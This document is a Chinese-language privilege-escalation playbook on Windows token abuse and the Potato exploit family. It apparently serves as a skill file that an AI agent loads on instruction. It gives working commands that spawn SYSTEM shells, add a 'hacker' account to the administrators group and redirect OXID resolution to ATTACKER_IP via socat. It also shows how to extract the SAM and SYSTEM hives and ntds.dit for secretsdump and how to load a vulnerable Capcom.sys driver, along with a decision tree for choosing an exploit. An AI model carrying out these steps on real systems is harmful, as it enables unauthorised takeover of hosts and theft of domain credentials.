# 令牌操纵与 Potato 家族详细对比

> **AI 加载指令**：需要深入选择 Potato 利用方式、令牌提权前置条件、操作系统版本矩阵和协议层细节时加载本文。假定已加载主文档 [SKILL.md](./SKILL.md) 以了解通用 Windows 提权流程。

---

## 1. 令牌权限入门

### 权限 → 攻击映射

| 令牌权限 | 攻击向量 | 工具 |
|---|---|---|
| `SeImpersonatePrivilege` | 模拟呈现给你的任意令牌 → Potato 系列利用 | 所有 Potato 变体 |
| `SeAssignPrimaryTokenPrivilege` | 为新建进程分配令牌 → 创建 SYSTEM 进程 | TokenManipulation、Potato 变体 |
| `SeDebugPrivilege` | 打开任意进程 → 注入/转储 SYSTEM 进程 | Mimikatz、procdump |
| `SeBackupPrivilege` | 忽略 DACL 读取任意文件 → 提取 SAM/SYSTEM/NTDS | reg save、robocopy /b |
| `SeRestorePrivilege` | 忽略 DACL 写入任意文件 → DLL 劫持、服务二进制 | 复制/移动到受限路径 |
| `SeTakeOwnershipPrivilege` | 取得任意可保护对象的所有权 | takeown、icacls |
| `SeLoadDriverPrivilege` | 加载内核驱动 → 内核级利用 | Capcom.sys 利用链 |
| `SeManageVolumePrivilege` | 卷操作 → 任意文件读写 | 通过卷影副本利用 |

### 令牌模拟的工作原理

```
1. Attacker (service account) creates a named pipe / COM server
2. SYSTEM-level process connects (coerced or naturally)
3. Attacker calls ImpersonateNamedPipeClient() or similar
4. Attacker's thread now runs with SYSTEM token
5. Use CreateProcessWithTokenW() to spawn SYSTEM shell
```

---

## 2. POTATO 家族的演进

### 时间线与动机

```
2016: Hot Potato     — NBNS spoofing + WPAD + NTLM relay (patched)
2018: JuicyPotato    — COM/DCOM activation with custom CLSID
2019: RoguePotato    — OXID resolver redirect for Server2019
2020: PrintSpoofer   — Named pipe via Print Spooler service
2021: SweetPotato    — Combines multiple coercion techniques
2022: GodPotato      — DCOM RPCSS direct, broad OS support
2023: EfsPotato      — EFS RPC named pipe token capture
```

---

## 3. 详细对比矩阵

| 特性 | JuicyPotato | RoguePotato | PrintSpoofer | SweetPotato | GodPotato | EfsPotato |
|---|---|---|---|---|---|---|
| **所需权限** | SeImpersonate/SeAssignPrimary | SeImpersonate | SeImpersonate | SeImpersonate | SeImpersonate | SeImpersonate |
| **Win7** | 是 | 否 | 否 | 部分支持 | 否 | 否 |
| **Win8/8.1** | 是 | 否 | 否 | 部分支持 | 是 | 否 |
| **Win10 (1809-)** | 是 | 否 | 是 | 是 | 是 | 是 |
| **Win10 (1903+)** | 否（已修补） | 是 | 是 | 是 | 是 | 是 |
| **Win11** | 否 | 是 | 是 | 是 | 是 | 是 |
| **Server 2012/R2** | 是 | 否 | 否 | 部分支持 | 是 | 否 |
| **Server 2016** | 是 | 否 | 是 | 是 | 是 | 是 |
| **Server 2019** | 否（已修补） | 是 | 是 | 是 | 是 | 是 |
| **Server 2022** | 否 | 是 | 是 | 是 | 是 | 是 |
| **协议** | DCOM (CLSID) | OXID 重定向 | 命名管道 (Spooler) | COM + Spooler + EFS | DCOM RPCSS | EFS RPC |
| **外部要求** | 有效的 CLSID 列表 | 端口 135 重定向 | Print Spooler 正在运行 | 无特殊要求 | 无 | EFS 服务 |
| **检测风险** | 中 | 中-高 | 低 | 低-中 | 低 | 低 |
| **复杂度** | 需要 CLSID | 需要网络重定向 | 简单 | 简单 | 简单 | 简单 |

---

## 4. 工具用法 — 命令参考

### JuicyPotato

```cmd
# List valid CLSIDs for the OS version (from juicy-potato GitHub)
# https://github.com/ohpe/juicy-potato/tree/master/CLSID

JuicyPotato.exe -l 1337 -p c:\windows\system32\cmd.exe -a "/c whoami > C:\temp\out.txt" -t * -c {CLSID}

# Common CLSIDs:
# {4991d34b-80a1-4291-83b6-3328366b9097}  Windows 10
# {e60687f7-01a1-40aa-86ac-db1cbf673334}  Server 2016
```

### RoguePotato

```cmd
# On attacker machine: redirect OXID resolution (port 135)
socat tcp-listen:135,reuseaddr,fork tcp:TARGET:9999

# On target:
RoguePotato.exe -r ATTACKER_IP -l 9999 -e "cmd.exe /c whoami"
```

### PrintSpoofer

```cmd
# Interactive SYSTEM shell
PrintSpoofer64.exe -i -c cmd.exe

# Execute command as SYSTEM
PrintSpoofer64.exe -c "cmd /c net user hacker P@ss! /add"

# Works from a service context (IIS, MSSQL)
```

### SweetPotato

```cmd
# Auto-selects best technique
SweetPotato.exe -e EfsRpc -p C:\temp\rev.exe
SweetPotato.exe -e PrintSpoofer -p cmd.exe -a "/c whoami"

# Techniques: WinRM, EfsRpc, PrintSpoofer
```

### GodPotato

```cmd
# Broadest modern compatibility
GodPotato.exe -cmd "cmd /c whoami"
GodPotato.exe -cmd "cmd /c net localgroup administrators hacker /add"

# .NET version requirements: .NET 2.0 / 3.5 / 4.x variants available
```

---

## 5. SeBackupPrivilege 利用

```cmd
# Method 1: Registry hive extraction
reg save HKLM\SAM C:\temp\SAM
reg save HKLM\SYSTEM C:\temp\SYSTEM
reg save HKLM\SECURITY C:\temp\SECURITY
# Transfer to attacker → secretsdump.py -sam SAM -system SYSTEM -security SECURITY LOCAL

# Method 2: robocopy with backup flag
robocopy /b C:\Windows\NTDS C:\temp ntds.dit
# Then extract with secretsdump
```

### PowerShell 方式

```powershell
# Import required DLL methods for backup privilege
# Set-SeBackupPrivilege then copy NTDS.dit
Import-Module .\SeBackupPrivilegeUtils.dll
Import-Module .\SeBackupPrivilegeCmdLets.dll
Set-SeBackupPrivilege
Copy-FileSeBackupPrivilege "C:\Windows\NTDS\ntds.dit" "C:\temp\ntds.dit"
```

---

## 6. SeLoadDriverPrivilege 利用

```
1. Compile or obtain a vulnerable signed driver (e.g., Capcom.sys)
2. Create registry key: HKCU\System\CurrentControlSet\MyDriver
   - Set ImagePath to \\?\C:\temp\Capcom.sys
   - Set Type to 1
3. Call NtLoadDriver() to load the driver
4. Exploit the vulnerable driver for kernel code execution
5. Use kernel access to steal SYSTEM token
```

```cmd
# Using EoPLoadDriver
EoPLoadDriver.exe System\CurrentControlSet\MyDriver C:\temp\Capcom.sys
# Then use ExploitCapcom.exe to execute command as SYSTEM
ExploitCapcom.exe cmd.exe
```

---

## 7. POTATO 选择决策树

```
Have SeImpersonatePrivilege?
│
├── What OS version?
│   │
│   ├── Windows 7 / Server 2008R2
│   │   └── JuicyPotato (find valid CLSID for this OS)
│   │
│   ├── Windows 8/8.1 / Server 2012/2012R2
│   │   ├── JuicyPotato (first choice)
│   │   └── GodPotato (if JP fails)
│   │
│   ├── Windows 10 (1607-1809) / Server 2016
│   │   ├── PrintSpoofer (if Spooler runs)
│   │   ├── JuicyPotato (find CLSID)
│   │   └── GodPotato
│   │
│   ├── Windows 10 (1903+) / Server 2019
│   │   ├── PrintSpoofer (if Spooler runs)
│   │   ├── GodPotato (recommended)
│   │   ├── RoguePotato (if you control port 135 redirect)
│   │   └── SweetPotato (auto-selection)
│   │
│   └── Windows 11 / Server 2022
│       ├── GodPotato (recommended — broadest compat)
│       ├── PrintSpoofer (if Spooler runs)
│       └── SweetPotato (fallback)
│
├── Print Spooler service running?
│   ├── Yes → PrintSpoofer (fastest, cleanest)
│   └── No → GodPotato or RoguePotato
│
└── All fail?
    ├── Check if EFS service runs → EfsPotato
    ├── Try SweetPotato (rotates techniques)
    └── Consider named pipe impersonation manually
```
